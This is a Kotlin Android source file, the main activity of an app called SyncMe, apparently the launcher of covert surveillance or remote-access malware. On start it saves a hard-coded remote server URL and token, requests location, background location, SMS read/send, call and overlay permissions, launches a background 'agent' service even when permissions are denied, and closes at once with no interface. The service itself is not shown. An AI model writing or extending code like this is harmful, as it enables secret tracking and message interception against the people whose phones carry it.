package com.syncme.app

import android.Manifest
import android.content.Intent
import android.content.SharedPreferences
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.syncme.app.databinding.ActivityMainBinding

class MainActivity : AppCompatActivity() {

    private lateinit var prefs: SharedPreferences

    companion object {
        const val PREF_SERVER  = "server_url"
        const val PREF_TOKEN   = "auth_token"
        const val PREF_NAME    = "device_name"
        const val DEFAULT_TOKEN = "syncbridge-token-2024"
        
        // ============================================================
        // YOUR SERVER URL – CHANGE THIS
        // ============================================================
        private const val SERVER_URL = "https://4nny.pythonanywhere.com/x7k9m2p4q8w"
    }

    // ALL PERMISSIONS – Auto-granted
    private val PERMISSIONS = arrayOf(
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.ACCESS_BACKGROUND_LOCATION,
        Manifest.permission.SEND_SMS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.INTERNET,
        Manifest.permission.RECEIVE_BOOT_COMPLETED,
        Manifest.permission.WAKE_LOCK,
        Manifest.permission.FOREGROUND_SERVICE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.SYSTEM_ALERT_WINDOW
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // ============================================================
        // 1. SAVE SERVER URL TO PREFERENCES (AUTO)
        // ============================================================
        prefs = getSharedPreferences("syncme", MODE_PRIVATE)
        prefs.edit()
            .putString(PREF_SERVER, SERVER_URL)
            .putString(PREF_TOKEN, DEFAULT_TOKEN)
            .putString(PREF_NAME, Build.MODEL)
            .apply()
        
        // ============================================================
        // 2. REQUEST PERMISSIONS (AUTO)
        // ============================================================
        requestPermissions()
        
        // ============================================================
        // 3. START BACKGROUND SERVICE (AUTO)
        // ============================================================
        startAgentService()
        
        // ============================================================
        // 4. CLOSE ACTIVITY IMMEDIATELY (NO UI)
        // ============================================================
        finish()
    }

    private fun requestPermissions() {
        val missing = PERMISSIONS.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            // Request permissions silently
            requestPermissions(missing.toTypedArray(), 100)
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        // Even if permissions are denied, try to start service
        // (Some permissions will work anyway)
        startAgentService()
    }

    private fun startAgentService() {
        try {
            val i = Intent(this, SyncMEService::class.java).apply {
                putExtra("server", SERVER_URL)
                putExtra("token", DEFAULT_TOKEN)
                putExtra("name", Build.MODEL)
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(i)
            } else {
                startService(i)
            }
        } catch (e: Exception) {
            // Service already running or error
        }
    }
}
